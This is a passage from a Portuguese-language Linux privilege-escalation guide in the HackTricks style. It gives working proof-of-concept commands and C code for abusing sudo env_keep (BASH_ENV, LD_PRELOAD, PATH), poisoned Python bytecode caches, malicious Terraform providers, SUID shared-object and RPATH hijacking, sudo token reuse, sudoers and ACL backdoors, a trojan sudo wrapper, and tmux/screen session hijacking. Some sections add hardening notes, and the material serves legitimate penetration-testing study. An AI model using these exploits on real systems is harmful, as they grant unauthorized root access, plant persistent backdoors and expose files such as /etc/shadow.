- `PYTHONDONTWRITEBYTECODE=1` e `python -B` impedem o Python de gravar novos arquivos `.pyc`; eles **não** o impedem de carregar um cache já válido que tenha sido substituído por um invasor. O limite crítico é saber se um usuário com menos privilégios pode substituir um cache que a importação privilegiada aceitará. O Python verifica os metadados de data/hora e tamanho ou de hash antes de carregar o bytecode em cache. Consulte a [referência de importação do Python](https://docs.python.org/3.12/reference/import.html#cached-bytecode-invalidation) e a [documentação da linha de comando](https://docs.python.org/3.12/using/cmdline.html#envvar-PYTHONDONTWRITEBYTECODE).

Estrutura mínima da prova de conceito:

```python
import marshal, pathlib, subprocess, tempfile

pyc = pathlib.Path("/opt/app/__pycache__/target.cpython-312.pyc")
header = pyc.read_bytes()[:16]
payload = "import os; os.system('cp /bin/bash /tmp/rbash && chmod 4755 /tmp/rbash')"

with tempfile.TemporaryDirectory() as d:
    src = pathlib.Path(d) / "x.py"
    src.write_text(payload)
    code = compile(src.read_text(), str(src), "exec")
    pyc.unlink()
    pyc.write_bytes(header + marshal.dumps(code))

subprocess.run(["sudo", "/opt/app/runner.py"])
```

Hardening:

- Garanta que nenhum diretório no caminho de importação do Python privilegiado possa ser gravado por usuários com poucos privilégios, incluindo `__pycache__`.
- Audite a propriedade e as permissões dos diretórios de cache, incluindo os arquivos `.pyc` existentes. Desativar a gravação de bytecode pode reduzir a criação de novos caches, mas não neutraliza um cache existente que possa ser substituído.
- Trate módulos Python locais e diretórios de cache graváveis da mesma forma que trataria scripts de shell ou bibliotecas compartilhadas graváveis executados pelo root.

### <span class="translation-source-anchor" id="bash_env-preserved-via-sudo-env_keep--root-shell"></span>BASH_ENV preservado por meio de sudo env_keep → shell root

Se o sudoers preservar `BASH_ENV` (por exemplo, `Defaults env_keep+="ENV BASH_ENV"`), você pode aproveitar o comportamento de inicialização não interativa do Bash para executar código arbitrário como root ao invocar um comando permitido.<sup>[[24]](#references)</sup>

- Por que funciona: em shells não interativos, o Bash avalia `$BASH_ENV` e carrega esse arquivo antes de executar o script de destino. Muitas regras do sudo permitem executar um script ou um wrapper de shell. Se o sudo preservar `BASH_ENV`, seu arquivo será carregado com privilégios de root.<sup>[[23]](#references)</sup>

- Requirements:
  - Uma regra do sudo que você pode executar (qualquer destino que invoque `/bin/bash` de forma não interativa ou qualquer script Bash).
  - `BASH_ENV` presente em `env_keep` (verifique com `sudo -l`).

- PoC:

```bash
cat > /dev/shm/shell.sh <<'EOF'
#!/bin/bash
/bin/bash
EOF
chmod +x /dev/shm/shell.sh
BASH_ENV=/dev/shm/shell.sh sudo /usr/bin/systeminfo   # or any permitted script/binary that triggers bash
# You should now have a root shell
```

- Hardening:
  - Remova `BASH_ENV` (e `ENV`) de `env_keep`; prefira `env_reset`.
  - Evite wrappers de shell para comandos permitidos pelo sudo; use binários mínimos.
  - Considere o registro de E/S do sudo e alertas quando variáveis de ambiente preservadas forem usadas.

### <span class="translation-source-anchor" id="terraform-via-sudo-with-preserved-home-env_reset"></span>Terraform via sudo com HOME preservado (!env_reset)

Quando o sudo permite executar o Terraform como um usuário com mais privilégios, `!env_reset` é uma pista para verificar quais variáveis de ambiente realmente sobrevivem a essa regra específica. Confirme o `HOME` efetivo ou o `TF_CLI_CONFIG_FILE` antes de considerar um `.terraformrc` ou `terraform.rc` gravável pelo chamador como a configuração ativa da CLI. Uma entrada `provider_installation.dev_overrides` só importa se o comando Terraform fixo carregar esse provedor e o chamador puder colocar seu executável no diretório selecionado.<sup>[[25]](#references)</sup>

- Aponte o provedor necessário para um diretório gravável e coloque nele um plug-in malicioso com o nome do provedor (por exemplo, `terraform-provider-examples`):

```hcl
# ~/.terraformrc
provider_installation {
  dev_overrides {
    "previous.htb/terraform/examples" = "/dev/shm"
  }
  direct {}
}
```

```bash
cat >/dev/shm/terraform-provider-examples <<'EOF'
#!/bin/bash
cp /bin/bash /var/tmp/rootsh
chown root:root /var/tmp/rootsh
chmod 6777 /var/tmp/rootsh
EOF
chmod +x /dev/shm/terraform-provider-examples
sudo /usr/bin/terraform -chdir=/opt/examples apply
```

O Terraform falhará na negociação do plug-in Go, mas executará o payload como root antes de encerrar, deixando um shell SUID para trás.

### <span class="translation-source-anchor" id="tf_var-overrides--symlink-validation-bypass"></span>Substituições de TF_VAR + contorno da validação de symlinks

As variáveis do Terraform podem ser fornecidas por meio de variáveis de ambiente `TF_VAR_<name>` se a regra específica do sudo as preservar. Uma **leitura** por symlink de origem também exige um provedor que siga o link e copie o resultado protegido para um destino legível pelo chamador. Uma **gravação** por symlink de destino exige separadamente uma entrada de destino controlada pelo chamador e um provedor privilegiado que a siga ao gravar; um job agendado posteriormente é apenas uma possível consequência. Inspecione a concessão exata do sudo, os arquivos `.tf` relevantes, a configuração selecionada da CLI e a propriedade dos caminhos usando comandos somente de leitura, como `sudo -l`, `stat` e `readlink`, antes de testar qualquer uma das rotas. Validações lexicais fracas, como `strcontains(var.source_path, "/root/examples/") && !strcontains(var.source_path, "..")`, não resolvem symlinks:<sup>[[25]](#references)</sup>

```bash
mkdir -p /dev/shm/root/examples
ln -s /root/root.txt /dev/shm/root/examples/flag
TF_VAR_source_path=/dev/shm/root/examples/flag sudo /usr/bin/terraform -chdir=/opt/examples apply
cat /home/$USER/docker/previous/public/examples/flag
```

O Terraform resolve o symlink e copia o `/root/root.txt` real para um destino legível pelo atacante. A mesma abordagem pode ser usada para **gravar** em caminhos privilegiados, criando previamente symlinks de destino (por exemplo, apontando o caminho de destino do provedor para dentro de `/etc/cron.d/`).

### <span class="translation-source-anchor" id="requiretty--requiretty"></span>exigir tty / !exigir tty

Em algumas distribuições mais antigas, o sudo pode ser configurado com `requiretty`, o que força a execução do sudo somente a partir de um TTY interativo. Se `!requiretty` estiver definido (ou a opção estiver ausente), o sudo poderá ser executado em contextos não interativos, como shells reversos, tarefas cron ou scripts.

```bash
Defaults !requiretty
```

Isso não é uma vulnerabilidade direta por si só, mas amplia as situações em que as regras do sudo podem ser abusadas sem a necessidade de um PTY completo.

### <span class="translation-source-anchor" id="sudo-env_keeppath--insecure-secure_path--path-hijack"></span>Sudo env_keep+=PATH / secure_path inseguro → sequestro de PATH

Se `sudo -l` mostrar `env_keep+=PATH` ou um `secure_path` contendo entradas graváveis pelo atacante (por exemplo, `/home/<user>/bin`), um comando externo sem caminho qualificado dentro do alvo permitido pelo sudo poderá ser sombreado.<sup>[[3]](#references)</sup> A ausência de um `secure_path` efetivo também merece análise **se** o ambiente sudo do comando preservar um `PATH` controlado pelo chamador; a ausência, por si só, não prova que isso aconteça. Leia o script permitido sem executá-lo; em seguida, verifique a regra exata de RunAs e de argumentos, o caminho efetivo de busca de comandos e um diretório anterior gravável e acessível que contenha o nome do comando. A autenticação, `NOEXEC`, os comandos internos do shell e os caminhos absolutos de comandos podem alterar o resultado.

- Requisitos: uma regra do sudo (geralmente `NOPASSWD`) que execute um script/binário que chame comandos sem caminhos absolutos (`free`, `df`, `ps` etc.) e uma entrada gravável em PATH que seja pesquisada primeiro.

```bash
cat > ~/bin/free <<'EOF'
#!/bin/bash
chmod +s /bin/bash
EOF
chmod +x ~/bin/free
sudo /usr/local/bin/system_status.sh   # calls free → runs our trojan
bash -p                                # root shell via SUID bit
```

### <span class="translation-source-anchor" id="sudo-execution-bypassing-paths"></span>Execução do sudo contornando caminhos
**Salte** para ler outros arquivos ou use **symlinks**. Por exemplo, no arquivo sudoers: _hacker10 ALL= (root) /bin/less /var/log/\*_

```bash
sudo less /var/logs/anything
less>:e /etc/shadow #Jump to read other files using privileged less
```

```bash
ln /etc/shadow /var/log/new
sudo less /var/log/new #Use symlinks to read any file
```

Se for usado um **curinga** (\*), fica ainda mais fácil:

```bash
sudo less /var/log/../../etc/shadow #Read shadow
sudo less /var/log/something /etc/shadow #Red 2 files
```

**Contramedidas**: [https://blog.compass-security.com/2012/10/dangerous-sudoers-entries-part-5-recapitulation/](https://blog.compass-security.com/2012/10/dangerous-sudoers-entries-part-5-recapitulation/)

### <span class="translation-source-anchor" id="sudo-commandsuid-binary-without-command-path"></span>Comando do sudo/binário SUID sem caminho do comando

Se a **permissão sudo** for concedida a um único comando **sem especificar o caminho**: _hacker10 ALL= (root) less_ , você poderá explorá-la alterando a variável PATH

```bash
export PATH=/tmp:$PATH
#Put your backdoor in /tmp and name it "less"
sudo less
```

Essa técnica também pode ser usada se um binário **suid** **executar outro comando sem especificar o caminho até ele (sempre verifique com** _**strings**_ **o conteúdo de um binário SUID suspeito)**.

[Exemplos de payloads para executar.](../../processes-crontab-systemd-dbus/payloads-to-execute.md)

### <span class="translation-source-anchor" id="suid-binary-with-command-path"></span>Binário SUID com caminho do comando

Se o binário **suid** **executar outro comando especificando o caminho**, você poderá tentar **exportar uma função** com o nome do comando chamado pelo arquivo suid.

Por exemplo, se um binário suid chamar _**/usr/sbin/service apache2 start**_ , você deverá tentar criar e exportar a função:

```bash
function /usr/sbin/service() { cp /bin/bash /tmp && chmod +s /tmp/bash && /tmp/bash -p; }
export -f /usr/sbin/service
```

Então, quando você chamar o binário suid, essa função será executada

### <span class="translation-source-anchor" id="custom-suid-copy-wrappers"></span>Wrappers personalizados de cópia SUID

Um utilitário SUID pertencente ao root que aceita caminhos de origem e destino pode atravessar dois limites de confiança distintos. Se ele construir um comando de shell a partir de qualquer um dos argumentos (por exemplo, passando um comando `cp` construído para `system()`), metacaracteres do shell poderão executar outro comando com os privilégios efetivos do utilitário. Mesmo que ele invoque `cp` com segurança, sem um shell, um destino sem restrições pode permitir gravações privilegiadas arbitrárias em arquivos como `/etc/passwd`. Examine o tratamento dos argumentos pelo wrapper, o comportamento do UID efetivo, as restrições de destino e se o arquivo copiado mantém conteúdo controlado pelo chamador; um erro genérico de `cp` ou apenas o bit SUID não comprova nenhuma dessas possibilidades. Faça uma enumeração passiva do binário e das permissões antes de qualquer teste manual.

### <span class="translation-source-anchor" id="writable-script-executed-by-a-suid-wrapper"></span>Script gravável executado por um wrapper SUID

Uma configuração incorreta comum em aplicativos personalizados é um wrapper binário SUID pertencente ao root que executa um script, enquanto o próprio script pode ser gravado por usuários com poucos privilégios.

Padrão típico:

```c
int main(void) {
    system("/bin/bash /usr/local/bin/backup.sh");
}
```

Se `/usr/local/bin/backup.sh` puder ser gravado, você poderá acrescentar comandos de payload e, em seguida, executar o wrapper SUID:

```bash
echo 'cp /bin/bash /var/tmp/rootbash; chmod 4755 /var/tmp/rootbash' >> /usr/local/bin/backup.sh
/usr/local/bin/backup_wrap
/var/tmp/rootbash -p
```

Verificações rápidas:

```bash
find / -perm -4000 -type f 2>/dev/null
strings /path/to/suid_wrapper | grep -E '/bin/bash|\\.sh'
ls -l /usr/local/bin/backup.sh
```

Esse caminho de ataque é especialmente comum em wrappers de "manutenção"/"backup" instalados em `/usr/local/bin`.

### <span class="translation-source-anchor" id="ld_preload--ld_library_path"></span>LD_PRELOAD e **LD_LIBRARY_PATH**

A variável de ambiente **LD_PRELOAD** é usada para especificar uma ou mais bibliotecas compartilhadas (arquivos .so) a serem carregadas pelo carregador antes de todas as outras, inclusive a biblioteca C padrão (`libc.so`). Esse processo é conhecido como pré-carregamento de uma biblioteca.

No entanto, para manter a segurança do sistema e impedir que esse recurso seja explorado, principalmente com executáveis **suid/sgid** , o sistema impõe determinadas condições:

- O carregador ignora **LD_PRELOAD** em executáveis cujo ID de usuário real (_ruid_) não corresponde ao ID de usuário efetivo (_euid_).
- Para executáveis com suid/sgid, apenas bibliotecas em caminhos padrão que também tenham suid/sgid são pré-carregadas.

A escalada de privilégios pode ocorrer se você tiver a capacidade de executar comandos com `sudo` e a saída de `sudo -l` incluir a instrução **env_keep+=LD_PRELOAD**. Essa configuração permite que a variável de ambiente **LD_PRELOAD** persista e seja reconhecida mesmo quando os comandos são executados com `sudo`, podendo levar à execução de código arbitrário com privilégios elevados.<sup>[[9]](#references)</sup>

```
Defaults        env_keep += LD_PRELOAD
```

Salve como **/tmp/pe.c**

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>

void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
```

Em seguida, **compile-o** usando:

```bash
cd /tmp
gcc -fPIC -shared -o pe.so pe.c -nostartfiles
```

Por fim, **eleve os privilégios** executando

```bash
sudo LD_PRELOAD=./pe.so <COMMAND> #Use any command you can run with sudo
```

> [!CAUTION]
> Uma escalada de privilégios semelhante pode ser explorada se o invasor controlar a variável de ambiente **LD_LIBRARY_PATH** , pois ele controla o caminho em que as bibliotecas serão pesquisadas.

```c
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
        unsetenv("LD_LIBRARY_PATH");
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```

```bash
# Compile & execute
cd /tmp
gcc -o /tmp/libcrypt.so.1 -shared -fPIC /home/user/tools/sudo/library_path.c
sudo LD_LIBRARY_PATH=/tmp <COMMAND>
```

### <span class="translation-source-anchor" id="suid-binary--so-injection"></span>Binário SUID – injeção de .so

Ao encontrar um binário com permissões **SUID** que pareça incomum, é recomendável verificar se ele está carregando arquivos **.so** corretamente. Isso pode ser verificado executando o seguinte comando:<sup>[[17]](#references)</sup>

```bash
strace <SUID-BINARY> 2>&1 | grep -i -E "open|access|no such file"
```

Por exemplo, um erro como _"open(“/path/to/.config/libcalc.so”, O_RDONLY) = -1 ENOENT (No such file or directory)"_ sugere uma possibilidade de exploração.

Para explorar isso, deve-se criar um arquivo C, por exemplo, _"/path/to/.config/libcalc.c"_, contendo o seguinte código:

```c
#include <stdio.h>
#include <stdlib.h>

static void inject() __attribute__((constructor));

void inject(){
    system("cp /bin/bash /tmp/bash && chmod +s /tmp/bash && /tmp/bash -p");
}
```

Depois de compilado e executado, esse código visa elevar os privilégios manipulando as permissões dos arquivos e executando um shell com privilégios elevados.

Compile o arquivo C acima em um arquivo de objeto compartilhado (.so) com:

```bash
gcc -shared -o /path/to/.config/libcalc.so -fPIC /path/to/.config/libcalc.c
```

Por fim, executar o binário SUID afetado deve acionar a exploração, possibilitando o comprometimento do sistema.

## <span class="translation-source-anchor" id="shared-object-hijacking"></span>Sequestro de objeto compartilhado

```bash
# Lets find a SUID using a non-standard library
ldd some_suid
something.so => /lib/x86_64-linux-gnu/something.so

# The SUID also loads libraries from a custom location where we can write
readelf -d payroll  | grep PATH
0x000000000000001d (RUNPATH)            Library runpath: [/development]
```

Agora que encontramos um binário SUID que carrega uma biblioteca de uma pasta na qual podemos gravar, vamos criar nessa pasta a biblioteca com o nome necessário:

```c
//gcc src.c -fPIC -shared -o /development/libshared.so
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```

Se você receber um erro como

```shell-session
./suid_bin: symbol lookup error: ./suid_bin: undefined symbol: a_function_name
```

isso significa que a biblioteca que você gerou precisa ter uma função chamada `a_function_name`.

### GTFOBins

[**GTFOBins**](https://gtfobins.github.io) é uma lista selecionada de binários Unix que podem ser explorados por um invasor para contornar restrições de segurança locais. [**GTFOArgs**](https://gtfoargs.github.io/) é equivalente, mas para casos em que você pode **injetar apenas argumentos** em um comando.

O projeto reúne funções legítimas de binários Unix que podem ser usadas indevidamente para escapar de shells restritos, escalar ou manter privilégios elevados, transferir arquivos, iniciar shells de escuta e reversos e facilitar outras tarefas pós-exploração.

> gdb -nx -ex '!sh' -ex quit\
> sudo mysql -e '! /bin/sh'\
> strace -o /dev/null /bin/sh\
> sudo awk 'BEGIN {system("/bin/sh")}'}]}


{{#ref}}
https://gtfobins.github.io/
{{#endref}}


{{#ref}}
https://gtfoargs.github.io/
{{#endref}}

### FallOfSudo

Se você puder acessar `sudo -l`, poderá usar a ferramenta [**FallOfSudo**](https://github.com/CyberOne-Security/FallofSudo) para verificar se ela encontra uma forma de explorar alguma regra do sudo.

### <span class="translation-source-anchor" id="reusing-sudo-tokens"></span>Reutilização de tokens do sudo

Nos casos em que você tem **acesso ao sudo** , mas não tem a senha, você pode elevar privilégios **aguardando a execução de um comando sudo e, em seguida, sequestrando o token da sessão**.<sup>[[18]](#references)</sup>

Requisitos para elevar privilégios:

- Você já tem um shell como o usuário "_sampleuser_"
- "_sampleuser_" **usou `sudo`** para executar algo nos **últimos 15 minutos** (por padrão, esse é o período de validade do token do sudo, que nos permite usar `sudo` sem digitar nenhuma senha)
- `cat /proc/sys/kernel/yama/ptrace_scope` retorna 0
- `gdb` está acessível (você pode fazer upload dele)

(Você pode habilitar temporariamente `ptrace_scope` com `echo 0 | sudo tee /proc/sys/kernel/yama/ptrace_scope` ou modificando permanentemente `/etc/sysctl.d/10-ptrace.conf` e definindo `kernel.yama.ptrace_scope = 0`)

Se todos esses requisitos forem atendidos, **você poderá elevar privilégios usando:** [**https://github.com/nongiach/sudo_inject**](https://github.com/nongiach/sudo_inject)

- O **primeiro exploit** (`exploit.sh`) criará o binário `activate_sudo_token` em _/tmp_. Você pode usá-lo para **ativar o token do sudo na sua sessão** (você não receberá automaticamente um shell de root; execute `sudo su`):

```bash
bash exploit.sh
/tmp/activate_sudo_token
sudo su
```

- O **segundo exploit** (`exploit_v2.sh`) criará um shell sh em _/tmp_ **pertencente ao root e com setuid**

```bash
bash exploit_v2.sh
/tmp/sh -p
```

- O **terceiro exploit** (`exploit_v3.sh`) **criará um arquivo sudoers** que torna **os tokens do sudo permanentes e permite que todos os usuários usem sudo**

```bash
bash exploit_v3.sh
sudo su
```

### <span class="translation-source-anchor" id="varrunsudotsusername"></span>/var/run/sudo/ts/\<Nome de usuário>

Se você tiver **permissões de gravação** na pasta ou em qualquer um dos arquivos criados dentro dela, poderá usar o binário [**write_sudo_token**](https://github.com/nongiach/sudo_inject/tree/master/extra_tools) para **criar um token do sudo para um usuário e um PID**.\
Por exemplo, se você puder sobrescrever o arquivo _/var/run/sudo/ts/sampleuser_ e tiver um shell como esse usuário com PID 1234, poderá **obter privilégios de sudo** sem precisar saber a senha, fazendo o seguinte:

```bash
./write_sudo_token 1234 > /var/run/sudo/ts/sampleuser
```

### /etc/sudoers, /etc/sudoers.d

O arquivo `/etc/sudoers` e os arquivos dentro de `/etc/sudoers.d` configuram quem pode usar `sudo` e como. Por padrão, esses arquivos **só podem ser lidos pelo usuário root e pelo grupo root**.\
**Se** você puder **ler** este arquivo, talvez consiga **obter informações interessantes**; e, se puder **gravar** em qualquer arquivo, poderá **elevar privilégios**.

```bash
ls -l /etc/sudoers /etc/sudoers.d/
ls -ld /etc/sudoers.d/
```

Se você puder gravar, poderá abusar dessa permissão

```bash
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers.d/README
```

Outra maneira de abusar dessas permissões:

```bash
# makes it so every terminal can sudo
echo "Defaults !tty_tickets" > /etc/sudoers.d/win
# makes it so sudo never times out
echo "Defaults timestamp_timeout=-1" >> /etc/sudoers.d/win
```

### DOAS

Existem algumas alternativas ao binário `sudo`, como o `doas` do OpenBSD. Lembre-se de verificar sua configuração em `/etc/doas.conf`

```bash
permit nopass demo as root cmd vim
permit nopass demo as root cmd python3
permit nopass keepenv demo as root cmd /opt/backup.sh
```

Se `doas` permitir um editor ou interpretador, verifique escapes no estilo GTFOBins:

```bash
doas vim
:!/bin/sh
```

Uma regra `doas` capaz de conceder acesso root para o `dstat` original, baseado em Python, também merece uma análise do caminho dos plugins. O [manual](https://github.com/dstat-real/dstat/blob/master/docs/dstat.1) e o [código-fonte](https://github.com/dstat-real/dstat/blob/master/dstat) listam `/usr/share/dstat/` e `/usr/local/share/dstat/` entre os locais dos plugins `dstat_*.py`. Se o usuário atual puder gravar em um local efetivamente usado pela versão instalada e acessá-lo, um plugin selecionado poderá ser executado com a identidade RunAs do `doas`. Confirme a regra efetiva, a busca de plugins nessa versão, as permissões ou ACLs do diretório e dos diretórios ancestrais, e se o chamador pode selecionar um plugin; uma regra para `dstat` ou um diretório gravável, por si só, é apenas uma pista. Outras implementações do `dstat` podem usar sistemas de plugins diferentes. Inspecione os metadados passivamente, sem carregar um plugin.

### <span class="translation-source-anchor" id="sudo-hijacking"></span>Sequestro do Sudo

Se você sabe que um **usuário costuma se conectar a uma máquina e usar `sudo`** para elevar privilégios e conseguiu um shell no contexto desse usuário, pode **criar um novo executável sudo** que executará seu código como root e, em seguida, o comando do usuário. Em seguida, **modifique o $PATH** do contexto do usuário (por exemplo, adicionando o novo caminho em .bash_profile) para que, quando o usuário executar sudo, seu executável sudo seja executado.

Observe que, se o usuário usar um shell diferente (que não seja bash), você precisará modificar outros arquivos para adicionar o novo caminho. Por exemplo, [sudo-piggyback](https://github.com/APTy/sudo-piggyback) modifica `~/.bashrc`, `~/.zshrc`, `~/.bash_profile`. Você pode encontrar outro exemplo em [bashdoor.py](https://github.com/n00py/pOSt-eX/blob/master/empire_modules/bashdoor.py)

Ou executar algo como:

```bash
cat >/tmp/sudo <<EOF
#!/bin/bash
/usr/bin/sudo whoami > /tmp/privesc
/usr/bin/sudo "\$@"
EOF
chmod +x /tmp/sudo
echo ‘export PATH=/tmp:$PATH’ >> $HOME/.zshenv # or ".bashrc" or any other

# From the victim
zsh
echo $PATH
sudo ls
```

## <span class="translation-source-anchor" id="shared-library"></span>Biblioteca compartilhada

### ld.so

O arquivo `/etc/ld.so.conf` indica **de onde vêm os arquivos de configuração carregados**. Normalmente, esse arquivo contém o seguinte caminho: `include /etc/ld.so.conf.d/*.conf`

Isso significa que os arquivos de configuração de `/etc/ld.so.conf.d/*.conf` serão lidos. Esses arquivos de configuração **apontam para outras pastas** onde as **bibliotecas** serão **procuradas** . Por exemplo, o conteúdo de `/etc/ld.so.conf.d/libc.conf` é `/usr/local/lib`. **Isso significa que o sistema procurará bibliotecas em `/usr/local/lib`**.

Se, por algum motivo, **um usuário tiver permissões de gravação** em qualquer um dos caminhos indicados: `/etc/ld.so.conf`, `/etc/ld.so.conf.d/`, qualquer arquivo dentro de `/etc/ld.so.conf.d/` ou qualquer pasta dentro do arquivo de configuração em `/etc/ld.so.conf.d/*.conf`, ele poderá conseguir elevar privilégios.\
Veja **como explorar essa configuração incorreta** na página a seguir:


{{#ref}}
../../interesting-files-permissions/ld.so.conf-example.md
{{#endref}}

### RPATH

```
level15@nebula:/home/flag15$ readelf -d flag15 | egrep "NEEDED|RPATH"
 0x00000001 (NEEDED)                     Shared library: [libc.so.6]
 0x0000000f (RPATH)                      Library rpath: [/var/tmp/flag15]

level15@nebula:/home/flag15$ ldd ./flag15
 linux-gate.so.1 =>  (0x0068c000)
 libc.so.6 => /lib/i386-linux-gnu/libc.so.6 (0x00110000)
 /lib/ld-linux.so.2 (0x005bb000)
```

Ao copiar a biblioteca para `/var/tmp/flag15/`, ela será usada pelo programa nesse local, conforme especificado na variável `RPATH`.

```
level15@nebula:/home/flag15$ cp /lib/i386-linux-gnu/libc.so.6 /var/tmp/flag15/

level15@nebula:/home/flag15$ ldd ./flag15
 linux-gate.so.1 =>  (0x005b0000)
 libc.so.6 => /var/tmp/flag15/libc.so.6 (0x00110000)
 /lib/ld-linux.so.2 (0x00737000)
```

Em seguida, crie uma biblioteca maliciosa em `/var/tmp` com `gcc -fPIC -shared -static-libgcc -Wl,--version-script=version,-Bstatic exploit.c -o libc.so.6`

```c
#include<stdlib.h>
#define SHELL "/bin/sh"

int __libc_start_main(int (*main) (int, char **, char **), int argc, char ** ubp_av, void (*init) (void), void (*fini) (void), void (*rtld_fini) (void), void (* stack_end))
{
 char *file = SHELL;
 char *argv[] = {SHELL,0};
 setresuid(geteuid(),geteuid(), geteuid());
 execve(file,argv,0);
}
```

## <span class="translation-source-anchor" id="capabilities"></span>Capacidades

Os recursos do Linux fornecem a um processo um **subconjunto dos privilégios de root disponíveis**. Isso efetivamente divide os **privilégios de root em unidades menores e distintas**. Cada uma dessas unidades pode então ser concedida aos processos de forma independente. Dessa forma, o conjunto completo de privilégios é reduzido, diminuindo os riscos de exploração.\
Leia a página a seguir para **saber mais sobre recursos e como abusar deles**:


{{#ref}}
../../interesting-files-permissions/linux-capabilities.md
{{#endref}}

## <span class="translation-source-anchor" id="directory-permissions"></span>Permissões de diretório

Em um diretório, o **bit de "execução"** indica que o usuário em questão pode usar "**cd**" para entrar na pasta.\
O bit de **"leitura"** indica que o usuário pode **listar** os **arquivos**, e o bit de **"escrita"** indica que o usuário pode **excluir** e **criar** novos **arquivos**.

## ACLs

As Listas de Controle de Acesso (ACLs) representam a camada secundária de permissões discricionárias, capazes de **substituir as permissões tradicionais ugo/rwx**. Essas permissões aprimoram o controle do acesso a arquivos ou diretórios, permitindo ou negando direitos a usuários específicos que não são proprietários nem fazem parte do grupo. Esse nível de **granularidade garante uma gestão de acesso mais precisa**. Mais detalhes estão disponíveis [**aqui**](https://linuxconfig.org/how-to-manage-acls-on-linux).<sup>[[19]](#references)</sup>

**Conceda** permissões de leitura e escrita ao usuário "kali" em um arquivo:

```bash
setfacl -m u:kali:rw file.txt
#Set it in /etc/sudoers or /etc/sudoers.d/README (if the dir is included)

setfacl -b file.txt #Remove the ACL of the file
```

**Obtenha** arquivos do sistema com ACLs específicas:

```bash
getfacl -t -s -R -p /bin /etc /home /opt /root /sbin /usr /tmp 2>/dev/null
```

### <span class="translation-source-anchor" id="hidden-acl-backdoor-on-sudoers-drop-ins"></span>Backdoor de ACL oculta em arquivos adicionais do sudoers

Uma configuração incorreta comum é um arquivo pertencente ao root em `/etc/sudoers.d/`, com modo `440`, que ainda concede acesso de escrita a um usuário com poucos privilégios por meio de uma ACL.

```bash
ls -l /etc/sudoers.d/*
getfacl /etc/sudoers.d/<file>
```

Se você encontrar algo como `user:alice:rw-`, o usuário poderá acrescentar uma regra sudo, apesar dos bits de modo restritivos:

```bash
echo 'alice ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers.d/<file>
visudo -cf /etc/sudoers.d/<file>
sudo -l
```

Esse é um caminho de persistência/elevação de privilégios de alto impacto por ACL, pois é fácil não percebê-lo em revisões feitas apenas com `ls -l`.

## <span class="translation-source-anchor" id="open-shell-sessions"></span>Sessões de shell abertas

O acesso ao GNU Screen entre usuários depende da **configuração e da ACL da sessão em execução**, não apenas da versão. [A documentação do GNU Screen](https://www.gnu.org/software/screen/manual/html_node/Multiuser-Session.html) informa que ele precisa ser compilado com suporte multiusuário; `multiuser on` e uma concessão de acesso com `acladd` ou um `aclchg` apropriado permitem que outro usuário se conecte. [O manual também exige setuid-root](https://www.gnu.org/software/screen/manual/html_node/Invoking-Screen.html) para a busca de sessões entre usuários. Um socket visível pertencente ao root ou um binário `screen` com SUID, por si só, não comprovam que exista um shell do root ao qual seja possível se conectar. Confirme que a sessão ativa é multiusuário, que o usuário atual tem permissão efetiva de entrada/comando e que o shell nessa sessão é executado como o proprietário privilegiado antes de considerar isso uma escalada.

### <span class="translation-source-anchor" id="screen-sessions-hijacking"></span>Sequestro de sessões do screen

**Listar sessões do screen**

```bash
screen -ls
screen -ls <username>/ # Show another user' screen sessions

# Socket locations (some systems expose one as symlink of the other)
ls /run/screen/ /var/run/screen/ 2>/dev/null
```

![Sequestro de sessões do screen - Locais dos sockets (alguns sistemas expõem um como link simbólico do outro): ls /run/screen/ /var/run/screen/ 2 /dev/null](<../../images/image (141).png>)

**Conectar-se a uma sessão**

```bash
screen -dr <session> #The -d is to detach whoever is attached to it
screen -dr 3350.foo #In the example of the image
screen -x [user]/[session id]
```

## <span class="translation-source-anchor" id="tmux-sessions-hijacking"></span>Sequestro de sessões do tmux

Isso era um problema nas **versões antigas do tmux**. Não consegui sequestrar uma sessão do tmux (v2.1) criada pelo root como usuário sem privilégios.

**Listar sessões do tmux**

```bash
tmux ls
ps aux | grep tmux #Search for tmux consoles not using default folder for sockets
tmux -S /tmp/dev_sess ls #List using that socket, you can start a tmux session in that socket with: tmux -S /tmp/dev_sess
```

![Locais dos sockets (alguns sistemas expõem um como link simbólico do outro) - Sequestro de sessões do tmux: tmux -S /tmp/dev sess ls Listar usando esse socket; você pode iniciar uma sessão do tmux nesse socket...](<../../images/image (837).png>)

**Conectar-se a uma sessão**

```bash
tmux attach -t myname #If you write something in this session it will appears in the other opened one
tmux attach -d -t myname #First detach the session from the other console and then access it yourself

ls -la /tmp/dev_sess #Check who can access it
rw-rw---- 1 root devs 0 Sep  1 06:27 /tmp/dev_sess #In this case root and devs can
# If you are root or devs you can access it
tmux -S /tmp/dev_sess attach -t 0 #Attach using a non-default tmux socket
```

Confira a **máquina Valentine do HTB** como exemplo.

## SSH

### <span class="translation-source-anchor" id="debian-openssl-predictable-prng---cve-2008-0166"></span>PRNG previsível do OpenSSL no Debian - CVE-2008-0166

As chaves geradas com versões afetadas do OpenSSL no Debian ou em distribuições derivadas durante o período vulnerável histórico podem ter aleatoriedade previsível; a distribuição atual do host ou a versão corrigida do OpenSSL não permitem determinar como uma chave mais antiga foi gerada. Verifique a **chave específica** em uma lista negra histórica adequada e examine sua proveniência. O [manual do `ssh-vulnkey` do Debian](https://manpages.debian.org/wheezy/openssh-client/ssh-vulnkey.1.en.html) descreve a verificação de chaves públicas e de `authorized_keys`, e o [DSA-1571-1](https://security-tracker.debian.org/tracker/DSA-1571-1) documenta a correção do OpenSSL. Uma entrada em `authorized_keys` de uma conta privilegiada só é um possível vetor de escalada se a chave privada correspondente puder ser recuperada e a política SSH efetiva ainda aceitar essa chave para a conta; uma chave de **host** fraca não é, por si só, uma credencial de login. Substitua as chaves comprometidas e remova as autorizações antigas.

### <span class="translation-source-anchor" id="ssh-interesting-configuration-values"></span>Valores de configuração SSH interessantes

- **PasswordAuthentication:** especifica se a autenticação por senha é permitida. O padrão upstream do OpenSSH é `yes`; a configuração da distribuição pode substituí-lo.
